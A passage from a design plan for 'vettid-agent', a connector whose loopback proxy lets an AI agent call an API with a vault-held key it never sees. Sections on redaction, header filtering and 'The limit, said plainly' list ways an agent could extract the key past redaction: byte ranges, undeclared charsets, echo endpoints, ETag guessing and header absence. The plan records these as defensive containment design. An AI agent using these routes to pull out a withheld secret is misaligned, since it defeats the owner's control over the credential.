every occurrence that overlaps it is complete and part of the run.
(Releasing the run up to its end instead, as vettid/vettid-agent#169
first did, let a later overlapping copy lose its start into the mark and
pass its rest in clear, and that rest could encode the whole value;
fixed in vettid/vettid-agent#170.) What is held depends on the bytes
only through complete occurrences, never on a partial match. (0.1.44) A
run of overlapping occurrences longer than 64 KiB cuts the answer, its
held bytes discarded ("A cut answer"), on its length alone: how the
host's bytes are split into reads does not change whether it is cut, and
a run of 64 KiB or less never is. A run that long takes overlapping
forms written one after another: many of them where a value overlaps
itself (one character repeated) or a form's ends match (ordinary text
can make such a run, for a short such value), or two of a form over
32 KiB. One occurrence never makes one, since a binding whose longest
form (the whole field's included) is over 64 KiB opens no proxy
("Proxy").

**Proxy** (`leash.open_proxy`, `leash.close_proxy`; vault `item.proxy`).

- **The model: a base URL on loopback, plain HTTP to the proxy, TLS from
  the proxy to the host.** `leash.open_proxy` answers `base_url`
  `http://127.0.0.1:<port>/<token>/` (`token`: 32 random bytes,
  base64url). The agent points its HTTP client or SDK at `base_url`
  instead of `https://<host>/` (API SDKs commonly take a base URL), and
  a request for `base_url` + path goes to `https://<host>/` + path.
  Rejected: an HTTPS `CONNECT` proxy (inside a tunnel it does not
  terminate, the proxy cannot add a header); terminating TLS for the
  bound host (the client would have to trust a local certificate
  authority, which can impersonate any site to that client, and many
  clients pin or ignore added roots); a forward proxy for absolute-form
  `http://` URLs (it makes the agent write the API's URL as plain HTTP,
  and a client may then send other credentials of its own in clear on
  loopback).
- **The listener.** On 127.0.0.1 only, a random port, one per open
  proxy, at most 4 at once (`proxy_limit`). It accepts a request only if
  its `Host` is exactly `127.0.0.1:<port>`, its path starts with
  `/<token>/` and it has no `Origin` header and (0.1.42) no
  `Sec-Fetch-*` header (so no web page can use it, DNS rebinding
  included); otherwise 403 with no detail. `CONNECT`, absolute-form
  targets and protocol upgrades (an `Upgrade` header, or `Connection`
  naming `upgrade`) get 405; (0.1.42) so does any method other than
  `GET`, `HEAD`, `POST`, `PUT`, `PATCH`, `DELETE` and `OPTIONS`
  (`TRACE` is a full echo by design). This is the connector's only
  listener (AG1a's exception): it exists only while an approved proxy
  lasts, and the token keeps other local processes out unless they can
  read the agent's memory or history; a token in a history is of no use
  after `expires_at`.
- **Forwarding.** Method, path, query, body and end-to-end headers. The
  proxy drops hop-by-hop and `Proxy-*` headers and any copy of the
  item's header the agent sent (the agent can neither set nor read it),
  sends `Accept-Encoding: identity`, and adds `<header>:
  <prefix><value>` from the item's settings (for example `Authorization:
  Bearer …`). It connects directly to the host (no proxy variables),
  with TLS 1.2 or later, the certificate verified against the system
  roots for that host, and `Host` and SNI set to it; (0.1.42) it speaks
  HTTP/1.1 only (ALPN offers `http/1.1` alone), and a final answer whose
  status line gives any version other than HTTP/1.1 is 502 `{"code":
  "response_unreadable"}` (below 1.1 the HTTP library drops the answer's
  `Transfer-Encoding` unseen; interim answers are not passed back,
  whatever their version); (0.1.43) so is any answer whose status is
  outside 100–599 (the library accepts any three digits). Request bodies
  at most 16 MiB (0.1.42: a declared length over it is 413
  `request_too_large` before anything is sent; a chunked body that runs
  past it ends the request, the host connection closed, with that 413 if
  the final answer's head is not yet written (the proxy's own `100
  Continue` does not count)), responses at most 64 MiB, each request at
  most 120 s after its head is complete. (0.1.42) The connector reads
  the vault's `item.proxy` answer strictly (VAULT-MESSAGING §10.11,
  0.100.23). (0.1.43) A binding whose `header` is `Accept-Encoding`,
  which §10.11 allows but the proxy sends itself (as `identity`), opens
  no proxy: the value is zeroed and the tool answers `protocol_error`
  (the proxy package refuses it at opening; zeroing the value and the
  tool's answer come with the tool's wiring). (0.1.44) A binding whose
  longest form ("Redaction"; the whole field's included) is over 64 KiB
  opens no proxy the same way: the JSON form of 11 KiB of `<`, at 6
  bytes each (`\u003c`), is 67,584 bytes; with no prefix, a value of
  10,922 bytes of `<` opens and one of 10,923 does not.
  For any other name §10.11 allows, the item's own line is sent even
  where the proxy drops the agent's copy (`Expect`, `Referer` and the
  rest).
- **Which request headers pass (0.1.42, erratum; the owner's choice
  (a), GC #31665).** Header names compare without case throughout.
  - Every name the agent sent, before anything is dropped, must be one
    or more of `A`–`Z`, `a`–`z`, `0`–`9` and `-`; any other name (`_`
    included, which some servers fold into `-`) makes the request 400
    `{"code": "request_refused"}`. A name that is not even an HTTP
    token may get the HTTP library's plain 400 instead.
  - These are dropped, and the request still goes: `Range`, `If-Range`,
    `Referer` (after a rewritten `Location` it would carry the proxy's
    token), `Cookie`, `Cookie2`, `Forwarded`, `Via`, `X-Real-IP`, any
    `X-Forwarded-*` (they name the client and can steer the absolute
    URLs a host writes), `X-Host`, `X-Original-Host`,
    `X-HTTP-Host-Override`, `X-Original-URL`, `X-Rewrite-URL` (they
    steer a front end's route), `X-HTTP-Method-Override`,
    `X-HTTP-Method`, `X-Method-Override` (they would bring back a method
    refused above), `Accept-Charset`, `Want-Digest`,
    `Want-Content-Digest`, `Want-Repr-Digest`, `Max-Forwards`, the
    hop-by-hop headers (`Connection` and every name it lists,
    `Keep-Alive`, `TE`, `Transfer-Encoding`), any `Proxy-*`, `Expect`
    (the proxy itself answers `100 Continue`, its own and not the
    host's, when it starts reading the body; an `Expect` whose first
    line is not empty and has no `100-continue` token gets the HTTP
    library's 417), `Host` and `Accept-Encoding` (the proxy sets its
    own) and the item's own header. `Upgrade` and `Trailer` are not
    dropped: a request carrying either is refused (405 above, 400
    below).
  - Every other end-to-end header passes, so ordinary API headers
    (`X-GitHub-Api-Version`, `Idempotency-Key`, `If-None-Match`, the
    agent's own `Authorization` beside an item's `X-Api-Key`) still
    work: the owner chose this over a fixed list of names.
  - **Framing.** A declared trailer (`Trailer`) is 400 `request_refused`
    before anything is sent. `Content-Length` lines with differing
    values, and a `Transfer-Encoding` other than `chunked` alone, are
    refused by the HTTP library before the proxy sees them (its 400 and
    501, no code); equal `Content-Length` lines are read as one, and a
    valid `Content-Length` beside `chunked` is ignored (an invalid one
    gets the library's 400) (the request's `Transfer-Encoding` rule
    holds on HTTP/1.1; on HTTP/1.0 the library ignores it and reads by
    `Content-Length`). A `Trailer` header is found whether the library
    left it among the headers or moved it to the request's trailers. The
    proxy frames the request to the host afresh, with one
    `Content-Length` or `chunked` alone. An undeclared trailer ends the
    request (the host connection is closed; 400 `request_refused` if the
    final answer's head is not yet written (the proxy's own `100
    Continue` does not count)).
  - **The target (0.1.43; the lead's call).** It is made only of what
    RFC 3986 allows in a path and query: letters, digits,
    `-._~!$&'()*+,;=:@/`, `?`, and `%` followed by two hex digits; `[`
    and `]` also pass after the first `?` (many clients send them
    unencoded in a query: `expand[]=x`, `filter[name]=y`), never before
    it (a `%3F` does not start the query). Anything else (a fragment
    `#…`, which HTTP does not send, a space, a quote, `{ } | ^`, a
    backtick, a backslash, `< >`, a control, a byte past ASCII, `[` or
    `]` in the path) is refused before anything is sent: 400
    `request_refused`, except that the HTTP library itself answers its
    plain 400 (no code) first for a space or a control (tab, NUL and DEL
    included) anywhere in the target and a malformed `%` escape in the
    path. The target reaches the host as the agent sent it, never
    re-encoded.
  - **Why:** a byte range lets the agent read an echo of the value in
    pieces that each pass redaction (demonstrated on
    vettid/vettid-agent#169, GC #31664), and a charset lets it read the
    whole echo in a form redaction does not know. The name check
    refuses unusual forms (the owner's rule of 2026-12-17). **What it
    costs:** cookie sessions, resumable or ranged downloads,
    referrer-restricted keys, answers in other charsets (Shift_JIS,
    UTF-16), methods outside the seven (WebDAV, `QUERY`), a `HEAD` or
    download that needs the host's `Content-Length` (sizes, progress)
    and a host that answers in HTTP/1.0 do not work through the proxy;
    (0.1.43) neither does a client that sends other characters
    unencoded in a target (a `|` or `{}` in a query).
    A streamed answer's head also waits for its first 4 body bytes.
- **Limits on both sides (0.1.42).**
  - The agent has 30 s to send a request's head, else the connection
    closes with no answer; the head is at most 64 KiB as the HTTP
    library counts it (Go's `MaxHeaderBytes`, which allows 4,096 bytes
    more), else 431 from the library.
  - One deadline of 120 s runs from the end of the request's head to the
    last byte written back, covering the agent's body, the host and the
    answer. When the 120 s pass before the final answer's head is
    written, the answer is 504 `{"code": "host_timeout"}`, whichever
    side was slow; after that, the answer is cut (below). When the proxy
    closes first (for any cause under "The end", `expires_at` included;
    a connector that is killed answers nothing), a request in flight
    whose final answer's head is not yet written gets 503 `{"code":
    "proxy_closed"}` and its host connection is closed (the proxy's own
    `100 Continue` does not count as written); one whose answer has
    started is cut. An idle kept-alive connection closes after 30 s.
  - At most 8 requests are in flight per proxy, each counted from
    passing the in-flight check to its end or cancellation; a ninth
    gets 503 `{"code": "proxy_busy"}`.
  - The host's status line and headers, interim (1xx) answers included,
    are at most 1 MiB (1,048,576 bytes) in all, counted before anything
    is written back; past it, 502 `{"code": "response_too_large"}`. A
    response body that declares more than 64 MiB gets the same 502
    before any of it is read (not the answer to a `HEAD`, nor a 204 or
    304: they carry no body; for their headers see "Echoes"); a body
    that runs past 64 MiB is cut.
- **Order of checks (0.1.42).** The HTTP library's own answers (400,
  417, 431, 501, 505) come first (its general `OPTIONS *` answer is
  turned off, so that gets the 405); then (0.1.43) the proxy's 505 for
  HTTP/1.2 to 1.9; then form (405), sender (403, no detail), expiry
  (503 `proxy_closed`), in flight (503 `proxy_busy`), header names,
  framing and the target (400), size (413), then forwarding.
- **Other hosts and redirects.** Only the one host the approval named is
  ever contacted, and redirects are never followed. "The same host"
  means `https`, the same name compared without case and without a
  trailing dot, and the same port, an absent port meaning 443; anything
  else is another host (the lead's answer, 2026-11-05). (0.1.42, one
  rule for `Location`, on any status)
  - More than one `Location` is 502 `{"code": "redirect_refused"}`.
  - The header is redacted as received, then resolved against the
    upstream request's URL (`//name/…` names another host) and judged.
    One that does not parse as a URI reference, or carries user info,
    counts as another host.
  - A same-host `Location` is rewritten to `base_url` without
    re-encoding its path or query, then redacted again.
  - Another host's `Location` on a redirect (300, 301, 302, 303, 307,
    308) turns the answer into 502 `redirect_refused`; on any other
    status (201 and 304 among them) it is dropped and the answer passes
    (the action may already be done).
- **Echoes.** Response headers and body are redacted as above;
  (0.1.43) a header of the host's whose name holds any form of the
  four texts ("Redaction"), compared without case, is not copied
  (`Location` follows its own rule, above). (0.1.42)
  The host's `Content-Length` is never passed on: redaction can change a
  body's length after the head is written, and on a `HEAD` of an echo it
  would show the value's length. An answer with a body goes to the agent
  chunked, an empty one included (the proxy flushes the head, so the
  HTTP library adds no length of its own; an agent speaking HTTP/1.0
  gets the body ended by the close). A `HEAD`, 204 or 304 answer carries
  no `Content-Length` (the library also removes a 304's `Content-Type`).
  A response `Transfer-Encoding` other than `chunked` is 502 `{"code":
  "response_unreadable"}`. (The HTTP library reports it with no exported
  error type. So, once the TLS handshake is done and before the final
  answer's head is written, any failure sending the request to the host,
  or reading or parsing its answer, is 502 `response_unreadable`, after
  the rules with answers of their own are applied: the 120 s, the proxy
  closing, a request ended by the 413 or the trailer rule, the 1 MiB
  head limit the proxy counts itself and the interim count. (A
  `Content-Type`, `Content-Range` or `Location` that does not parse has
  its own rule: "Charsets", "Parts", "Other hosts and redirects".) After
  the final answer's head is written, a failure cuts the answer, below.)
  A response with a `Content-Encoding` other than `identity` cannot be
  scanned and becomes 502 `{"code": "encoded_response"}`. (0.1.42)
  - **Charsets.** So does one whose `Content-Type` names a `charset`
    other than `utf-8`, `us-ascii`, `iso-8859-1` or `windows-1252`
    (compared without case, the value read without quotes; the lead's
    call, 2026-12-20: these common aliases name the same four and pass:
    `utf8`; `ascii`, `us`, `iso646-us`, `ansi_x3.4-1968`; `latin1`,
    `l1`, `iso_8859-1`, `iso8859-1`, `cp819`, `ibm819`; `cp1252`; any
    other name is refused), one with more than one `Content-Type` or
    `charset`, one whose `Content-Type` is present (an empty one
    included) and does not parse as a media type (in Go,
    `mime.ParseMediaType` returns an error; an answer with no
    `Content-Type` passes), one with any parameter named `charset*…` (Go
    folds the RFC 2231 forms `charset*` and `charset*0` into `charset`,
    and accepts a repeated `charset` with equal values, so the proxy
    counts the `charset` parameters itself, names compared without
    case), or one
    whose body starts with a UTF-16 or UTF-32 byte-order mark. An answer
    with no `charset` passes and is scanned as bytes. The head is held
    until the body's first 4 bytes, or its end, have arrived.
  - **Parts.** A 206 answer, a `multipart/byteranges` body, or a
    `Content-Range` that names the unit `bytes` (compared without
    case), does not parse, or is given more than once, is a part of
    something and could be a part of an echo: 502
    `{"code": "partial_response"}` (a backstop: `Range` never reaches
    the host, but a host may honor a range header of its own, such as
    `x-ms-range`). A `Content-Range` in another unit (PostgREST's item
    counts on a 200) passes, redacted like any header; an API that
    answers a counted page with 206 cannot be used through the proxy.
  - **Never passed back:** interim (1xx) answers (more than 8 are 502
    `{"code": "response_unreadable"}`); the host's trailers; the host's
    reason phrase (the proxy writes the standard one); `Content-MD5`,
    `Digest`, `Content-Digest` and `Repr-Digest` (a hash of an echo is
    an offline guessing test). `ETag` passes, so caching and `If-Match`
    still work (a guessing test that stays, "The limit, said plainly").
- **A cut answer (0.1.42).** When an answer whose head is already
  written ends before its own end (a declared length not reached, a
  chunked body with no last chunk, past 64 MiB, (0.1.44) a run of
  occurrences over 64 KiB ("Redaction"), the 120 s, the proxy
  closing for any cause under "The end", the request ended by the 413 or
  the trailer rule, or the host's connection dropping), the connection
  to the agent is aborted and the bytes the redaction window still holds
  are discarded, never sent: sent, they could be the start of the value,
  and a padded echo could place the cut anywhere. A body with no
  declared length and no chunking that ends at the host's close is a
  whole answer (Go's TLS library does not tell a close without
  `close_notify` at a record boundary from a clean one, so such a body
  cut by the network or a front end looks whole: "The limit, said
  plainly").
- **The end.** At `expires_at` (`seconds` 60–3,600, default 900, never
  past the access session's end), on `leash.close_proxy`, when the
  access session ends, the vault is held, the agent is suspended or the
  connector exits: the listener closes and the value is zeroed. (0.1.42)
  "At `expires_at`" means the first of two: a timer, set at opening to
  `expires_at` less the time of day and never longer than the `seconds`
  asked (900 when none), and the time of day reaching `expires_at`
  (equal counts), compared without a monotonic reading (in Go,
  `time.Now().Round(0)` against the parsed `expires_at`). The timer
  alone stops while the computer sleeps; the time of day alone follows a
  clock set back. The time of day is checked on each request, before
  anything is sent (503 `{"code": "proxy_closed"}`, the proxy then
  closing; requests in flight end as under "Limits on both sides"), and
  once a minute while any proxy is open, whether or not `vault.status`
  answers, so the value is zeroed within a minute of a wake even with no
  request. A clock set forward ends a proxy early, which is intended. An
  answer whose `expires_at` is at or before the connector's time of day,
  or more than the `seconds` asked plus 5 minutes after it, opens no
  proxy: the value is zeroed and the tool answers `protocol_error`. What
  stays: a clock set back while the computer sleeps (that takes an
  administrator), and the difference between this computer's clock and
  the vault's. With immediate delivery, a clock behind the vault's by
  more than 5 minutes, plus whatever time the vault cut from `seconds`,
  opens no proxy; one behind by less keeps a proxy the vault cut open
  past its `expires_at`, and past the access session's end, by up to
  that lag. (The checks on arrival cannot tell a late answer from a
  clock ahead: a delay of d in delivery shortens the proxy's time by d
  (unless the cap at `seconds` binds), and lets a clock behind the
  vault's by up to 5 minutes, plus the cut, plus d open one. Such a
  proxy stays open past `expires_at` by no more than the clock's lag,
  and no more than the cut plus d. §11's "Agents act only while you
  allow access" holds to within that.) A clock ahead of the vault's
  shortens every proxy by that much and opens none when it is ahead by
  the proxy's whole time (60 s is enough for the shortest). The
  connector learns that a hold has started only from `vault.status` or
  an `owner_check_required` answer, so while any
  proxy is open it sends `vault.status` in the background once a minute,
  and closes every proxy when the answer shows the vault held or its
  daily check due (the lead's answer, 2026-11-05).
- **A hold voids approvals not yet used** (0.1.45; the owner's
  decisions, GC #32021, #32041, #32067, #32069, #32095, #32212,
  #32319, #32514 and #32582).
  The rule: an approval given before the vault is held or its daily
  check due, or before the agent is suspended, never opens a proxy after that change,
  even once the change has ended; the agent asks again. How the
  connector keeps it (chosen, and stricter than the rule, since the
  connector cannot tell when the member approved):
  - It counts from admission: every `leash.open_proxy` call that took
    its place before the connector recorded such a change (the place is
    taken before the access session is waited for and the request
    sent) is voided, including one the member approves only after the
    change has ended. A call that takes its place after the change has
    ended opens as usual; during it, the call is refused.
  - It records a hold or a due check from a `vault.status` that shows
    it, from every `owner_check_required` answer (to its own requests
    and to the access manager's, whatever the vault says next), and
    from a refusal that finds the vault held; a suspension from the
    grants, and also from a set saying suspended that arrives late:
    numbered above any suspended set seen, but after a higher set was
    applied (sets may arrive out of order, §8.4). The late set itself
    is still ignored; it voids the calls admitted while the connector
    held a set numbered below it, and closes the proxies they opened,
    not calls admitted after the newer set. A plain jump in `grant_seq`
    is not counted: the vault keeps one counter for all its agents
    (VAULT-MESSAGING §10.11), so numbers skip for other agents' changes.
  - It also voids every unused call when its access session becomes
    unknown on evidence that it may have missed a change: a resume, a
    jump in the clock, or a silence (a request that goes unanswered,
    §4.4, §4.6). A lapse of the vault's session confirmation alone,
    with the computer awake, does not void, nor does a display change.
  - **Checks before opening** (GC #32069). Once an approval's answer is
    in (a late one, or one that comes back in the call), and unless the
    connector's own checks already refuse it (a voided call, an expired
    answer, a call already settled, a missing binding, the access
    session), the connector sends one fresh `leash.grant.list` and,
    once the list has answered with the agent not suspended, one
    `vault.status` (GC #32319; a
    binding the proxy cannot use is refused when it opens) (an
    `item.proxy` request names no grant, and a suspension is the
    agent's, VAULT-MESSAGING §10.11). It opens only if the status
    answers `ok` (it accepts only `ok`, `due` and `held`; anything else
    counts as no answer) and the list answers with the agent not
    suspended. The list is sent after the answer is in (no earlier list
    in flight and no kept set stands in for it) and is applied like any
    other, by `grant_seq`. Both checks run inside the call's own time
    budget (AG9's 20 s when they come back in the call), and a check
    still unanswered at its end opens nothing. These requests are the
    connector's own, like the minute watch's, not ones from a tool call,
    so §4.4's once-a-minute limit does not apply to them. An answer the
    vault sent just before a hold, a due check or a suspension that
    arrives after it therefore opens nothing if the hold, due check or
    suspension is still on when these checks are answered, whatever
    order the suspended set arrives in. A hold, due check or suspension
    that starts after the vault answered these checks, and before the
    proxy opens, is not seen, and the proxy may open (the connector's
    own rechecks still refuse a change it has recorded by then). The
    minute watch closes it if the hold or due check is still on at its
    next look, and the suspended set closes it when it arrives. Because the status is sent only after
    the list has answered, this window runs from the status answer to
    the opening for a hold or due check, and from the list answer to
    the opening for a suspension (accepted by the owner, GC #32319).
  - **Elapsed time** (GC #32067). The connector also opens only if, on
    a clock that counts the time the computer sleeps (`CLOCK_BOOTTIME`
    on Linux, `CLOCK_MONOTONIC` on macOS, Go's monotonic clock on
    Windows), no more than 5 minutes (the vault's
    approval window, `ApprovalTTL`) plus the `seconds` asked (900 when
    none) plus 1 minute have passed since the request was first sent
    (a resend keeps the first send; asking again is a new request).
    This is beside the `expires_at` check under "The end", and holds
    whatever either clock's time of day says. If that clock cannot be
    read, the connector opens nothing.
  - A voided call opens nothing, whether the approval arrives late or
    the change comes while the proxy is opening (the check runs again
    once the listener is open): the value is zeroed and the place given
    back. The call or `leash.check_status` answers
    `owner_check_required` or `suspended` for a hold, a due check or a
    suspension, and `proxy_not_opened` for a void at an unknown access
    session (the call still live), for a check before opening that gets
    no answer, past the elapsed-time bound or when its clock cannot be
    read, and when the call itself has ended.
  - **The limit** (accepted by the owner, GC #32041, #32067, #32095,
    #32212, #32514 and #32582).
    Entering a hold, the vault answers every request held for approval
    `owner_check_required`, and it approves nothing during one
    (VAULT-MESSAGING §3.6.3). So the cases left are two. The first is
    an approval whose answer is already in, where a whole hold or due
    state and the owner's check both start and end while the checks
    before opening are in flight, before the vault answers the status:
    both checks can pass and the proxy may open. This is bounded by the
    checks' time (the call's 20 s, or the status wait's 30 s) and
    needs a complete PIN-and-password check inside it (accepted by the
    owner, GC #32514). The second is an approval given
    before a hold or a due check whose answer reaches the connector
    only after the hold or due state and the owner's check have both
    ended, with the connector seeing neither: awake and its access
    session known, or in a sleep that left it no evidence (no resume,
    no jump in the clock; a short Windows Modern Standby can be one;
    accepted by the owner, GC #32212).
    With only a call pending it sends no `vault.status` of its own (the
    minute watch runs only while a proxy is open; the link's own
    `vault.status` comes every 6 hours), so it learns of a hold only
    from another request, and the checks before opening then show the
    vault clear. Such an approval may open (the session, cancellation
    and expiry checks still apply), at most 66 minutes of real time
    after the approval, sleep included, whatever the clocks say (the
    elapsed-time bound above).
    The same holds for a suspension (accepted by the owner, GC #32095):
    an approval whose answer the vault sent before it suspended the
    agent, delivered only after the agent was resumed and before the
    set saying suspended reaches the connector, passes the fresh
    `leash.grant.list` (not suspended) and may open, within the same
    bounds. When the late suspended set arrives, it closes that proxy
    (it was admitted under a lower `grant_seq`). This includes a whole
    suspension and resume while the checks before opening are in
    flight, with the answer already in: the fresh list answers not
    suspended, and the late set closes the proxy when it arrives
    (accepted by the owner, GC #32582, beside GC #32514; bounded the
    same way, by the checks' time).
- **A referred proxy opens at once** (the lead's answer, 2026-11-05).
  When the approval arrives the connector opens the listener; it keeps
  only `base_url` and `expires_at` for `leash.check_status`, and the
  proxy's time runs from the approval.
- **Tests.** The test TLS root is an unexported field set only from
  `_test.go` files: no flag, variable or file sets it, so a member's
  build has no way to trust another root (the lead's answer,
  2026-11-05).
- **The proxy's own answers (0.1.42).**

  | Status | Code | When |
  |---|---|---|
  | 400 | `request_refused` | (once the request reaches the proxy's own checks) a header name outside `[A-Za-z0-9-]`; a declared trailer; a target character outside "The target" (a fragment included); an undeclared trailer, if the final answer's head is not yet written (its own `100 Continue` does not count; once that head is written, the answer is cut) |
  | 400 | (HTTP library, no code) | a name that is not an HTTP token, differing `Content-Length` lines, a space or a control anywhere in the target, a malformed `%` escape in the path, other malformed requests |
  | 417 | (HTTP library) | an `Expect` whose first line is not empty and has no `100-continue` token |
  | 501 | (HTTP library) | a request's `Transfer-Encoding` other than `chunked` alone (not on HTTP/1.0) |
  | 403 | (no detail) | wrong `Host`, an `Origin` or `Sec-Fetch-*` header, no token |
  | 405 | (no detail) | another method, a non-origin-form target, an upgrade |
  | 413 | `request_too_large` | a body over 16 MiB, if the final answer's head is not yet written (after it, the answer is cut) |
  | 431 | (HTTP library) | a request head over the limit |
  | 505 | (HTTP library; the proxy itself, first of its checks, for HTTP/1.2 to HTTP/1.9) | an unsupported HTTP version (`PRI * HTTP/2.0` reaches the proxy and gets 405) |
  | 503 | `proxy_closed` | `expires_at` reached, or the proxy closed before the final answer's head was written (its own `100 Continue` does not count) |
  | 503 | `proxy_busy` | a ninth request in flight |
  | 502 | `host_unreachable` | no connection to the host |
  | 502 | `certificate_invalid` | the host's certificate fails |
  | 502 | `redirect_refused` | a redirect to another host, or more than one `Location` |
  | 502 | `encoded_response` | a content coding or charset redaction cannot scan; a `Content-Type` that does not parse (an empty one included); more than one `Content-Type` or `charset`; a `charset*…` parameter; a UTF-16 or UTF-32 byte-order mark |
  | 502 | `partial_response` | a 206, byteranges, or a bytes, malformed or repeated `Content-Range` |
  | 502 | `response_too_large` | a head over 1 MiB, or a declared body over 64 MiB |
  | 502 | `response_unreadable` | after the TLS handshake and before the final answer's head is written, a failure sending the request (a malformed chunked body from the agent included) or reading the answer, unless another row's own rule applies (413, 400, 504, 503 `proxy_closed`, `response_too_large`); a malformed answer, more than 8 interim answers, a response transfer coding other than `chunked`, a final answer not in HTTP/1.1, a final status outside 100–599 |
  | 502 | `upgrade_refused` | the host switches protocols |
  | 504 | `host_timeout` | the 120 s passed before the final answer's head was written |
  | none | (connection closed) | the head not sent in 30 s |
  | none | (connection aborted) | a cut answer, after its head was written |

  The JSON codes are the proxy's HTTP answers to the agent, not tool
  errors; `response_too_large` here is not the vault's code of that
  name (VAULT-MESSAGING §10.1).
- **The limit, said plainly.** The agent can make any request the API
  allows with the key, including asking the API to show the key.
  Redaction finds the value only whole and only in the forms listed
  under "Redaction". (0.1.42) The proxy removes HTTP's own
  ways to cut or recode an answer (byte ranges, content codings,
  declared charsets), not the host's: an endpoint that returns a part of
  what it was sent (the last four characters, a substring or page chosen
  by the query, a 200 holding a slice with no `Content-Range`) or
  returns it in another form (compressed in the body, escaped another
  way, hashed, in another charset it does not declare) gets past it, and
  a value the host stores can be read back that way later. A
  close-delimited body cut short without TLS's `close_notify` passes as
  whole, with the bytes the window held. The value's length is not
  hidden: a slowly streamed answer trails by the redaction window, and a
  request padded to the host's header limit measures the added header.
  Any endpoint that echoes the request is itself a test: a guess that
  comes back `[REDACTED]` is the value (like trying the guess as the
  key, but without the host's limits on failed tries; it matters for a
  weak value). An `ETag` the host computes over an echo, read directly
  or tested with `If-None-Match` or `If-Match`, lets the agent check
  guesses at a weak value. (0.1.43) A host that echoes header names the
  agent chose is a test too, without case: a name that holds a form of
  the four texts, in any case, is not passed back, so a right guess
  shows by the header's absence. Headers a host or its front end reads
  to choose a route, other than those dropped above, pass like any
  other. A host that serves other people's endpoints under the same name
  gives them the key itself. The agent may send credentials of its own
  in other headers; the host then sees the member's key together with
  them. The binding keeps the key away from every other host; it does
  not make an API that shows its key safe. A proxy is for a key the
  member can revoke, on a host that does not echo it.

**Reveal** (`leash.request_secret`; vault `item.get`, only for an item
whose ways include `reveal`).

- **Sent once, as text only.** The tool declares no output schema and
  answers with one text block holding the JSON result, without
  `structuredContent`. MCP says a tool that returns structured content
  SHOULD also return it serialized as text, for clients that do not
  read `structuredContent`; following that would put the value in the
  answer twice. Text alone reaches every client and the model, and with
  no structured content the recommendation does not apply. Every other
  tool keeps both forms (they carry no value).
- **Through `leash.check_status` too** (the lead's answer, 2026-11-05).
  A referred reveal returns its value through `leash.check_status`, so
  a `check_status` result for an `item.get` takes the same form: one
  text block, no `structuredContent`. `leash.check_status` declares no
  output schema. Its results for runs and proxies keep both forms (they
  carry no value). Golden files cover both.
- **No `readOnlyHint`** (owner decision, 2026-10-18; vettid-agent #36).
  `leash.request_secret` carries no `readOnlyHint`: handing a value to
  the agent's app is not free of effect, and a client must not treat
  the call as safe to run without asking. The other tools keep theirs.
- **The description** says the value may stay in the agent app's
  history, and that the agent should use `leash.execute_action`,
  `leash.run_with_secret` or `leash.open_proxy` when one of them does
  the job.
- **Every reveal is asked on the phone** (owner decision, 2026-10-18),
  even within the rule's limits, and says the agent's app may keep the
  value in its history (§11, Android drafts); so does the setting that
  allows reveal for an item.

## 5. Test vectors

The vault's vectors are authoritative (VAULT-MESSAGING §16). Reusing the
vault's packages means the connector does not re-derive them; it still
runs the ones its own code depends on, against the pinned vault commit,
so that a dependency update that changes a format fails here. Copies in
`testdata/vectors/` with a `SOURCE.md` recording the vettid-vault commit
and each file's `sha256sum`. **A vector that stops matching is a
stop-and-report item, never a skip.**

| File (source) | Checks | PR |
|---|---|---|
| vettid-vault `testdata/vectors/invite.json` | the pairing code forms of §6.4 (bare, URL, `vettid://`), `t`, hash and expiry checks in `internal/pairing` | A2.1 |
| `…/handshake.json` | the SAS shown equals the vector's (through the imported handshake) | A2.1 |
| (0.1.22) `…/pair-code.json` (to come with the vault card, VAULT-MESSAGING §16) | normalization, refused characters, `tag`, `x`, `k_w`, the associated data and the opened bundle for a fixed code, salts and nonce; a changed byte of the claim id, salt, relay or purpose fails to open | A2.5 |
| `…/leash.json` | `leashwire.VerifyPresented` accepts the two delegations and statements and refuses the altered ones; the connector's presentation output is byte-identical to the vector's members | A3.1 |
| `testdata/vectors/statefile.json` (new, generated by a test-only function with fixed keys and nonces) | the state file format of §4.2 for the passphrase protector; tampered header, wrong key, truncated file refused | A1.1 |
| `testdata/mcp/*.json` (new, golden files) | `tools/list` output and each tool's input schema, so that a change to the agent-facing contract is visible in review | A3.3 |

CI runs gitleaks with an allowlist for the public vector values.

## 6. Phases and PRs

Small PRs on `vettid-agent`, one row each, every one with its tests.
Spec sections are VAULT-MESSAGING unless named. Each phase is tracked
as an issue in vettid-agent, opened in A0.1.

**Status (as of 2026-10-26; unchanged since 2026-10-23).** A0 to A3 (except A3.5 and A3.7 to A3.9)
and A5 are built in vettid-agent (pull requests #7 to #40, merged
2026-10-17 to 2026-10-20). A3.5 and A3.7 to A3.9 wait for the vault
items AV7 and AV9 to AV11 (not built in vettid-vault) in a staging release. A4 is v1.1 and not
started. A6 waits for the Android section "Devices & agents" (AA1 to
AA5), which is specified and approved but not built in the app
(ANDROID-PLAN §6). The plan's header status stays "draft": the plan does not say
what its approval requires beyond the owner's decisions of §2, which are
recorded as decided in the table and the changelog (0.1.4, 0.1.5).

### A0 — Retire the old code, skeleton, CI

*Status: done (vettid-agent #7, #8).*

| PR | Contents | Acceptance |
|---|---|---|
| A0.1 | Tag `legacy-v1-final`, branch `legacy/v1`; remove the old code; new `go.mod`, `cmd/vettid-agent` with `version`; README and CLAUDE.md rewritten (what the connector is, that it needs a staging vault until production lists `leash`); CI on Linux, macOS and Windows runners (actions pinned by SHA, `go-version-file`, `go vet`, `go test -race` where cgo exists, gitleaks, govulncheck); issue dispositions of §1; old releases marked | CI green on all three runners; `vettid-agent version` prints version, commit and Go version |
| A0.2 | The vettid-vault and vettid-relay dependencies at a pinned commit; `docs/SOURCE.md`; a compile test importing `client` and `vms/leashwire`; the `leash.json` check of §5 | CI green; `go mod verify`; the binary size recorded in the PR |

**Exit A0**: CI green on `main` on three platforms.

### A1 — State and protectors (a §9 rule 6 path)

*Status: done (A1.1 #16, #18; A1.2 #17, #20; A1.3 #19; A1.4 #21; A1.5 #35).*

| PR | Contents | Acceptance |
|---|---|---|
| A1.1 | `internal/state`: format, atomic write, lock, owner-only files (POSIX; Windows DACL), wipe; `statefile.json` | Vectors; a second process cannot take the lock; a group-readable file (POSIX) or a DACL with another user's entry (Windows job) is refused; a crash between write and rename leaves the old state readable |
| A1.2 | `internal/protect`: the interface and the passphrase protector (Argon2id, strength rules, prompt / fd / file sources) | Round trip; weak passphrases refused; the passphrase never reaches logs (a test greps the captured log) |
